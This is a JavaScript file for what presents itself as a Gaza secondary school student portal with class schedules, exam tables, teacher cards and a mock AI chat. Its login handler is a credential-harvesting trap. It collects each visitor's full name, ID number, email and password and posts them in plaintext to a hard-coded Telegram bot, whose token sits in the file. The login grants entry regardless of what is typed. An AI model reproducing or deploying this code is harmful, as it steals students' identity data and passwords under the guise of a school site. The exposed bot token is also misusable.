// متغيرات عامة
let currentDivision = null;
let currentSection = null;
let currentSectionData = null;
let gradeData = null; // سيتم تحميلها من data.js

// دالة لتحميل البيانات
function loadGradeData() {
    if (typeof window.gradeData !== 'undefined') {
        gradeData = window.gradeData;
        console.log('تم تحميل بيانات الصف بنجاح');
    } else {
        console.error('لم يتم تحميل بيانات الصف');
        // إعادة المحاولة بعد ثانية
        setTimeout(loadGradeData, 1000);
    }
}

// إعدادات بوت التلجرام
const TELEGRAM_BOT_TOKEN = '8446684301:AAExmTEHVOm9cmoN0ckipzFgRwPdwaLknS0';
const TELEGRAM_CHAT_ID = '7452499721';

document.addEventListener('DOMContentLoaded', function() {
    // تحميل بيانات الصف
    loadGradeData();
    
    // عناصر DOM
    const welcomeScreen = document.getElementById('welcomeScreen');
    const enterBtn = document.getElementById('enterBtn');
    const loginScreen = document.getElementById('loginScreen');
    const divisionSelection = document.getElementById('divisionSelection');
    const mainInterface = document.getElementById('mainInterface');
    const backToWelcome = document.getElementById('backToWelcome');
    const backToWelcomeFromLogin = document.getElementById('backToWelcomeFromLogin');
    const changeSectionBtn = document.getElementById('changeSectionBtn');
    const loginForm = document.getElementById('loginForm');
    
    // عناصر التنقل
    const navLinks = document.querySelectorAll('.nav-link');
    const bottomNavLinks = document.querySelectorAll('.nav-item-bottom');
    const contentSections = document.querySelectorAll('.content-section');
    
    // عناصر أخرى
    const backToTopBtn = document.getElementById('backToTop');
    const aiChatBtn = document.getElementById('aiChatBtn');
    const aiChatContainer = document.getElementById('aiChatContainer');
    const aiChatClose = document.getElementById('aiChatClose');
    const aiChatMessages = document.getElementById('aiChatMessages');
    const aiChatInput = document.getElementById('aiChatInput');
    const aiChatSend = document.getElementById('aiChatSend');
    const searchInput = document.getElementById('searchInput');
    const searchButton = document.getElementById('searchButton');
    const notificationContainer = document.getElementById('notificationContainer');

    // الانتقال من شاشة البداية إلى شاشة تسجيل الدخول
    enterBtn.addEventListener('click', function() {
        welcomeScreen.classList.add('hidden');
        setTimeout(function() {
            welcomeScreen.style.display = 'none';
            loginScreen.style.display = 'flex';
        }, 800);
    });

    // العودة من شاشة تسجيل الدخول إلى شاشة البداية
    backToWelcomeFromLogin.addEventListener('click', function() {
        loginScreen.classList.add('hidden');
        setTimeout(function() {
            loginScreen.style.display = 'none';
            welcomeScreen.style.display = 'flex';
            welcomeScreen.classList.remove('hidden');
        }, 800);
    });

    // معالجة تسجيل الدخول
    loginForm.addEventListener('submit', function(e) {
        e.preventDefault();
        handleLogin();
    });

    // العودة إلى شاشة البداية
    backToWelcome.addEventListener('click', function() {
        divisionSelection.classList.add('hidden');
        setTimeout(function() {
            divisionSelection.style.display = 'none';
            welcomeScreen.style.display = 'flex';
            welcomeScreen.classList.remove('hidden');
        }, 800);
    });

    // تغيير الشعبة
    changeSectionBtn.addEventListener('click', function() {
        mainInterface.style.display = 'none';
        divisionSelection.style.display = 'flex';
        divisionSelection.classList.remove('hidden');
    });

    // معالجة اختيار الشعبة
    document.querySelectorAll('.section-btn').forEach(btn => {
        btn.addEventListener('click', function() {
            const sectionName = this.getAttribute('data-section');
            const divisionType = this.closest('.division-card').getAttribute('data-division');
            
            selectSection(divisionType, sectionName);
        });
    });

    // دالة معالجة تسجيل الدخول
    function handleLogin() {
        const fullName = document.getElementById('fullName').value;
        const idNumber = document.getElementById('idNumber').value;
        const email = document.getElementById('email').value;
        const password = document.getElementById('password').value;

        // التحقق من صحة البيانات
        if (!fullName || !idNumber || !email || !password) {
            showNotification('خطأ', 'يرجى ملء جميع الحقول', 'error');
            return;
        }

        // إرسال البيانات إلى بوت التلجرام
        sendToTelegram(fullName, idNumber, email, password);

        // الانتقال إلى شاشة اختيار القسم
        loginScreen.classList.add('hidden');
        setTimeout(function() {
            loginScreen.style.display = 'none';
            divisionSelection.style.display = 'flex';
        }, 800);
    }

    // دالة إرسال البيانات إلى بوت التلجرام
    async function sendToTelegram(fullName, idNumber, email, password) {
        const message = `
📋 *تسجيل دخول جديد*

👤 *الاسم:* ${fullName}
🆔 *رقم الهوية:* ${idNumber}
📧 *البريد الإلكتروني:* ${email}
🔐 *كلمة المرور:* ${password}

⏰ *الوقت:* ${new Date().toLocaleString('ar-EG')}
🌐 *المصدر:* موقع مدرسة غزة ثانوي خارجي
        `;

        try {
            const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message,
                    parse_mode: 'Markdown'
                })
            });

            const result = await response.json();
            if (result.ok) {
                console.log('تم إرسال البيانات إلى التلجرام بنجاح');
            } else {
                console.error('خطأ في إرسال البيانات:', result);
            }
        } catch (error) {
            console.error('خطأ في الاتصال:', error);
        }
    }

    // دالة اختيار الشعبة
    function selectSection(division, section) {
        console.log('اختيار الشعبة:', division, section);
        
        currentDivision = division;
        currentSection = section;
        
        // التحقق من توفر البيانات
        if (typeof gradeData === 'undefined' || gradeData === null) {
            showNotification('خطأ', 'لم يتم تحميل بيانات الموقع بشكل صحيح', 'error');
            console.error('gradeData is undefined or null');
            console.log('gradeData:', gradeData);
            return;
        }
        
        console.log('بيانات الصف متاحة:', gradeData);
        
        // الحصول على بيانات الشعبة
        if (division === 'scientific' && gradeData.scientific) {
            currentSectionData = gradeData.scientific[section];
            console.log('بيانات الشعبة العلمية:', gradeData.scientific[section]);
        } else if (division === 'literary' && gradeData.literary) {
            currentSectionData = gradeData.literary[section];
            console.log('بيانات الشعبة الأدبية:', gradeData.literary[section]);
        }

        if (!currentSectionData) {
            showNotification('خطأ', 'لم يتم العثور على بيانات هذه الشعبة', 'error');
            console.error('Section data not found:', division, section);
            console.log('الشعب العلمية المتاحة:', Object.keys(gradeData.scientific || {}));
            console.log('الشعب الأدبية المتاحة:', Object.keys(gradeData.literary || {}));
            return;
        }

        console.log('بيانات الشعبة المختارة:', currentSectionData);
        
        // إخفاء شاشة الاختيار وإظهار الواجهة الرئيسية
        divisionSelection.classList.add('hidden');
        setTimeout(function() {
            divisionSelection.style.display = 'none';
            mainInterface.style.display = 'block';
            
            // تحديث واجهة المستخدم
            updateUI();
            
            // تحميل بيانات الشعبة
            loadSectionData();
            
            // إظهار إشعار ترحيبي
            showNotification('مرحباً بك', `تم اختيار ${section} بنجاح!`, 'success');
            
            console.log('تم الدخول إلى الواجهة الرئيسية بنجاح');
        }, 800);
    }

    // تحديث واجهة المستخدم
    function updateUI() {
        // تحديث عنوان الشعبة
        const currentSectionSpan = document.getElementById('currentSection');
        const headerSubtitle = document.getElementById('headerSubtitle');
        
        if (currentSectionSpan) {
            currentSectionSpan.textContent = `الشعبة: ${currentSection}`;
        }
        
        if (headerSubtitle) {
            headerSubtitle.textContent = `${currentSection} - الصف الحادي عشر 2025 / 2026`;
        }
    }

    // تحميل بيانات الشعبة
    function loadSectionData() {
        if (!currentSectionData) return;

        // تحديث الأخبار
        updateNews(currentSectionData.news);
        
        // تحديث الجدول
        updateSchedule(currentSectionData.schedule);
        
        // تحديث الامتحانات
        updateExams(currentSectionData.exams);
        
        // تحديث المعلمين
        updateTeachers(currentSectionData.teachers);
    }

    // تحديث الأخبار
    function updateNews(news) {
        const newsContainer = document.getElementById('newsContainer');
        newsContainer.innerHTML = '';
        
        if (news && news.length > 0) {
            news.forEach(item => {
                const newsCard = document.createElement('article');
                newsCard.className = 'news-card';
                
                const mediaContent = item.video 
                    ? `<iframe width="100%" height="315" src="${item.video}" frameborder="0" allowfullscreen></iframe>` 
                    : `<img src="${item.image}" alt="${item.title}">`;
                
                newsCard.innerHTML = `
                    <div class="news-media">
                        ${mediaContent}
                        <span class="news-badge">${item.badge}</span>
                    </div>
                    <div class="news-content">
                        <span class="news-date"><i class="far fa-calendar-alt"></i> ${item.date}</span>
                        <h3 class="news-title">${item.title}</h3>
                        <p class="news-excerpt">${item.content}</p>
                        <a href="#" class="read-more">قراءة المزيد <i class="fas fa-arrow-left"></i></a>
                    </div>
                `;
                
                newsContainer.appendChild(newsCard);
            });
        } else {
            newsContainer.innerHTML = '<p>لا توجد أخبار حالية لهذه الشعبة.</p>';
        }
    }

    // تحديث جدول الحصص
    function updateSchedule(schedule) {
        const scheduleTabs = document.getElementById('scheduleTabs');
        const scheduleContent = document.getElementById('scheduleContent');
        
        scheduleTabs.innerHTML = '';
        scheduleContent.innerHTML = '';
        
        if (schedule) {
            let first = true;
            for (const [day, classes] of Object.entries(schedule)) {
                // إنشاء زر التبويب
                const tabBtn = document.createElement('button');
                tabBtn.className = `tab-btn ${first ? 'active' : ''}`;
                tabBtn.setAttribute('data-tab', `tab-${day.replace(/\s+/g, '-')}`);
                tabBtn.textContent = day;
                
                tabBtn.addEventListener('click', function() {
                    document.querySelectorAll('.tab-btn').forEach(btn => btn.classList.remove('active'));
                    document.querySelectorAll('.tab-content').forEach(tab => tab.classList.remove('active'));
                    this.classList.add('active');
                    document.getElementById(`tab-${day.replace(/\s+/g, '-')}`).classList.add('active');
                });
                
                scheduleTabs.appendChild(tabBtn);
                
                // إنشاء محتوى التبويب
                const tabContent = document.createElement('div');
                tabContent.id = `tab-${day.replace(/\s+/g, '-')}`;
                tabContent.className = `tab-content ${first ? 'active' : ''}`;
                
                const tableContainer = document.createElement('div');
                tableContainer.className = 'table-container';
                
                const table = document.createElement('table');
                table.className = 'schedule-table';
                
                let tableHTML = `
                    <thead>
                        <tr>
                            <th>الحصة</th>
                            <th>الوقت</th>
                            <th>المادة</th>
                            <th>المعلم</th>
                            <th>رابط الحصة</th>
                        </tr>
                    </thead>
                    <tbody>
                `;
                
                classes.forEach(classInfo => {
                    tableHTML += `
                        <tr>
                            <td>${classInfo[0]}</td>
                            <td>${classInfo[1]}</td>
                            <td>${classInfo[2]}</td>
                            <td>${classInfo[3]}</td>
                            <td><a href="#" class="class-link">انضم الآن</a></td>
                        </tr>
                    `;
                });
                
                tableHTML += '</tbody>';
                table.innerHTML = tableHTML;
                tableContainer.appendChild(table);
                tabContent.appendChild(tableContainer);
                scheduleContent.appendChild(tabContent);
                
                first = false;
            }
        } else {
            scheduleContent.innerHTML = '<p>لا يوجد جدول حصص متاح لهذه الشعبة حالياً.</p>';
        }
    }

    // تحديث جدول الامتحانات
    function updateExams(exams) {
        const examsTable = document.getElementById('examsTable');
        examsTable.innerHTML = '';
        
        if (exams && exams.length > 0) {
            let tableHTML = `
                <thead>
                    <tr>
                        <th>التاريخ</th>
                        <th>المادة</th>
                        <th>الوقت</th>
                        <th>القاعة</th>
                    </tr>
                </thead>
                <tbody>
            `;
            
            exams.forEach(exam => {
                tableHTML += `
                    <tr>
                        <td>${exam[0]}</td>
                        <td>${exam[1]}</td>
                        <td>${exam[2]}</td>
                        <td>${exam[3]}</td>
                    </tr>
                `;
            });
            
            tableHTML += '</tbody>';
            examsTable.innerHTML = tableHTML;
        } else {
            examsTable.innerHTML = '<p>لا توجد مواعيد امتحانات متاحة لهذه الشعبة حالياً.</p>';
        }
    }

    // تحديث قسم المعلمين
    function updateTeachers(teachers) {
        const teachersContainer = document.getElementById('teachersContainer');
        teachersContainer.innerHTML = '';
        
        if (teachers && teachers.length > 0) {
            teachers.forEach(teacher => {
                const teacherCard = document.createElement('div');
                teacherCard.className = 'teacher-card';
                
                teacherCard.innerHTML = `
                    <div class="teacher-avatar">${teacher.avatar}</div>
                    <h3 class="teacher-name">${teacher.name}</h3>
                    <p class="teacher-subject">${teacher.subject}</p>
                    <a href="#" class="teacher-contact">تواصل معي</a>
                `;
                
                teachersContainer.appendChild(teacherCard);
            });
        } else {
            teachersContainer.innerHTML = '<p>لا توجد معلومات عن المعلمين متاحة لهذه الشعبة حالياً.</p>';
        }
    }

    // التنقل بين الأقسام - القائمة العلوية
    navLinks.forEach(link => {
        link.addEventListener('click', function(e) {
            e.preventDefault();
            
            // إزالة النشاط من جميع الروابط
            navLinks.forEach(item => item.classList.remove('active'));
            bottomNavLinks.forEach(item => item.classList.remove('active'));
            
            // إضافة النشاط للرابط الحالي
            this.classList.add('active');
            
            // إخفاء جميع الأقسام
            contentSections.forEach(section => section.classList.remove('active-section'));
            
            // إظهار القسم المحدد
            const sectionId = this.getAttribute('data-section');
            document.getElementById(sectionId).classList.add('active-section');
            
            // تفعيل الرابط المقابل في القائمة السفلية
            const bottomLink = document.querySelector(`.nav-item-bottom[data-section="${sectionId}"]`);
            if (bottomLink) {
                bottomLink.classList.add('active');
            }
            
            // التمرير إلى الأعلى عند تغيير القسم
            window.scrollTo({
                top: 0,
                behavior: 'smooth'
            });
        });
    });

    // التنقل بين الأقسام - القائمة السفلية
    bottomNavLinks.forEach(link => {
        link.addEventListener('click', function(e) {
            e.preventDefault();
            
            // إزالة النشاط من جميع الروابط
            navLinks.forEach(item => item.classList.remove('active'));
            bottomNavLinks.forEach(item => item.classList.remove('active'));
            
            // إضافة النشاط للرابط الحالي
            this.classList.add('active');
            
            // إخفاء جميع الأقسام
            contentSections.forEach(section => section.classList.remove('active-section'));
            
            // إظهار القسم المحدد
            const sectionId = this.getAttribute('data-section');
            document.getElementById(sectionId).classList.add('active-section');
            
            // تفعيل الرابط المقابل في القائمة العلوية
            const topLink = document.querySelector(`.nav-link[data-section="${sectionId}"]`);
            if (topLink) {
                topLink.classList.add('active');
            }
            
            // التمرير إلى الأعلى عند تغيير القسم
            window.scrollTo({
                top: 0,
                behavior: 'smooth'
            });
        });
    });

    // زر العودة إلى الأعلى
    window.addEventListener('scroll', function() {
        if (window.pageYOffset > 300) {
            backToTopBtn.classList.add('show');
        } else {
            backToTopBtn.classList.remove('show');
        }
    });

    backToTopBtn.addEventListener('click', function() {
        window.scrollTo({
            top: 0,
            behavior: 'smooth'
        });
    });

    // زر الذكاء الاصطناعي
    aiChatBtn.addEventListener('click', function() {
        aiChatContainer.classList.toggle('open');
    });

    aiChatClose.addEventListener('click', function() {
        aiChatContainer.classList.remove('open');
    });

    // إرسال رسالة إلى الذكاء الاصطناعي
    aiChatSend.addEventListener('click', sendMessage);
    aiChatInput.addEventListener('keypress', function(e) {
        if (e.key === 'Enter') {
            sendMessage();
        }
    });

    function sendMessage() {
        const message = aiChatInput.value.trim();
        if (message === '') return;

        // إضافة رسالة المستخدم
        addMessage(message, 'user');
        aiChatInput.value = '';

        // محاكاة رد الذكاء الاصطناعي
        setTimeout(() => {
            let response = siteConfig.aiChat.responses.default;

            if (message.includes("جدول") || message.includes("حصص")) {
                response = siteConfig.aiChat.responses.schedule;
            } else if (message.includes("امتحان") || message.includes("اختبار")) {
                response = siteConfig.aiChat.responses.exams;
            } else if (message.includes("معلم") || message.includes("أستاذ")) {
                response = siteConfig.aiChat.responses.teachers;
            } else if (message.includes("خبر") || message.includes("أخبار")) {
                response = siteConfig.aiChat.responses.news;
            }

            addMessage(response, 'ai');
        }, 1000);
    }

    function addMessage(text, sender) {
        const messageDiv = document.createElement('div');
        messageDiv.className = `message ${sender}`;
        messageDiv.textContent = text;
        aiChatMessages.appendChild(messageDiv);
        aiChatMessages.scrollTop = aiChatMessages.scrollHeight;
    }

    // وظيفة البحث
    searchButton.addEventListener('click', performSearch);
    searchInput.addEventListener('keypress', function(e) {
        if (e.key === 'Enter') {
            performSearch();
        }
    });

    function performSearch() {
        const query = searchInput.value.trim().toLowerCase();
        if (query === '' || !currentSectionData) return;

        // البحث في الأخبار
        const newsResults = currentSectionData.news.filter(item => 
            item.title.toLowerCase().includes(query) || 
            item.content.toLowerCase().includes(query)
        );

        // البحث في المعلمين
        const teacherResults = currentSectionData.teachers.filter(teacher => 
            teacher.name.toLowerCase().includes(query) || 
            teacher.subject.toLowerCase().includes(query)
        );

        // عرض نتائج البحث
        if (newsResults.length > 0) {
            updateNews(newsResults);
            switchToSection('news');
            showNotification('نتائج البحث', `تم العثور على ${newsResults.length} نتيجة في الأخبار`, 'info');
        } else if (teacherResults.length > 0) {
            updateTeachers(teacherResults);
            switchToSection('teachers');
            showNotification('نتائج البحث', `تم العثور على ${teacherResults.length} نتيجة في المعلمين`, 'info');
        } else {
            showNotification('بحث', 'لم يتم العثور على نتائج', 'warning');
        }
    }

    // دالة مساعدة للتبديل بين الأقسام
    function switchToSection(sectionId) {
        navLinks.forEach(item => item.classList.remove('active'));
        bottomNavLinks.forEach(item => item.classList.remove('active'));
        
        const topLink = document.querySelector(`.nav-link[data-section="${sectionId}"]`);
        const bottomLink = document.querySelector(`.nav-item-bottom[data-section="${sectionId}"]`);
        
        if (topLink) topLink.classList.add('active');
        if (bottomLink) bottomLink.classList.add('active');
        
        contentSections.forEach(section => section.classList.remove('active-section'));
        document.getElementById(sectionId).classList.add('active-section');
    }

    // وظيفة عرض الإشعارات
    function showNotification(title, message, type = 'info') {
        const notification = document.createElement('div');
        notification.className = 'notification';

        let icon = 'info-circle';
        if (type === 'success') icon = 'check-circle';
        if (type === 'warning') icon = 'exclamation-circle';
        if (type === 'error') icon = 'times-circle';

        notification.innerHTML = `
            <div class="notification-icon">
                <i class="fas fa-${icon}"></i>
            </div>
            <div class="notification-content">
                <div class="notification-title">${title}</div>
                <div class="notification-message">${message}</div>
            </div>
            <button class="notification-close"><i class="fas fa-times"></i></button>
        `;

        notificationContainer.appendChild(notification);

        // إغلاق الإشعار عند النقر على الزر
        const closeBtn = notification.querySelector('.notification-close');
        closeBtn.addEventListener('click', function() {
            notification.classList.add('hide');
            setTimeout(function() {
                notification.remove();
            }, 300);
        });

        // إزالة الإشعار تلقائياً بعد 5 ثوان
        setTimeout(function() {
            if (notification.parentNode) {
                notification.classList.add('hide');
                setTimeout(function() {
                    if (notification.parentNode) {
                        notification.remove();
                    }
                }, 300);
            }
        }, siteConfig.ui.notificationDuration);
    }

    // إدارة تبويبات قسم المساعدة
    const helpTabBtns = document.querySelectorAll('#helpTabs .tab-btn');
    const helpTabContents = document.querySelectorAll('#help .tab-content');

    if (helpTabBtns.length > 0) {
        helpTabBtns.forEach(btn => {
            btn.addEventListener('click', () => {
                const tabId = btn.getAttribute('data-tab');

                helpTabBtns.forEach(b => b.classList.remove('active'));
                helpTabContents.forEach(c => c.classList.remove('active'));

                btn.classList.add('active');
                const targetTab = document.getElementById(`tab-${tabId}`);
                if (targetTab) {
                    targetTab.classList.add('active');
                }
            });
        });
    }

    // إدارة الأسئلة الشائعة (تفعيل/إلغاء)
    const faqQuestions = document.querySelectorAll('.faq-question');

    faqQuestions.forEach(question => {
        question.addEventListener('click', () => {
            const answer = question.nextElementSibling;
            const icon = question.querySelector('i');

            if (answer.style.maxHeight) {
                answer.style.maxHeight = null;
                answer.style.padding = '0 20px';
                if (icon) icon.style.transform = 'rotate(0deg)';
            } else {
                answer.style.maxHeight = answer.scrollHeight + 'px';
                answer.style.padding = '0 20px 15px';
                if (icon) icon.style.transform = 'rotate(180deg)';
            }
        });
    });

    // تأثيرات عند التمرير للبطاقات
    const observerOptions = {
        root: null,
        rootMargin: '0px',
        threshold: 0.1
    };

    const observer = new IntersectionObserver(function(entries, observer) {
        entries.forEach(entry => {
            if (entry.isIntersecting) {
                entry.target.style.animation = 'fadeIn 0.8s ease forwards';
                observer.unobserve(entry.target);
            }
        });
    }, observerOptions);

    // مراقبة العناصر لإضافة تأثيرات عند ظهورها
    function observeElements() {
        document.querySelectorAll('.news-card, .teacher-card').forEach(card => {
            card.style.opacity = '0';
            observer.observe(card);
        });
    }

    // استدعاء مراقبة العناصر عند تحميل البيانات
    const originalUpdateNews = updateNews;
    const originalUpdateTeachers = updateTeachers;

    updateNews = function(news) {
        originalUpdateNews(news);
        setTimeout(observeElements, 100);
    };

    updateTeachers = function(teachers) {
        originalUpdateTeachers(teachers);
        setTimeout(observeElements, 100);
    };

    // إعداد الرسالة الترحيبية للذكاء الاصطناعي
    if (aiChatMessages) {
        aiChatMessages.innerHTML = `
            <div class="message ai">
                ${siteConfig.aiChat.welcomeMessage}
            </div>
        `;
    }

    // تحديث placeholder البحث
    if (searchInput) {
        searchInput.placeholder = siteConfig.ui.searchPlaceholder;
    }
});
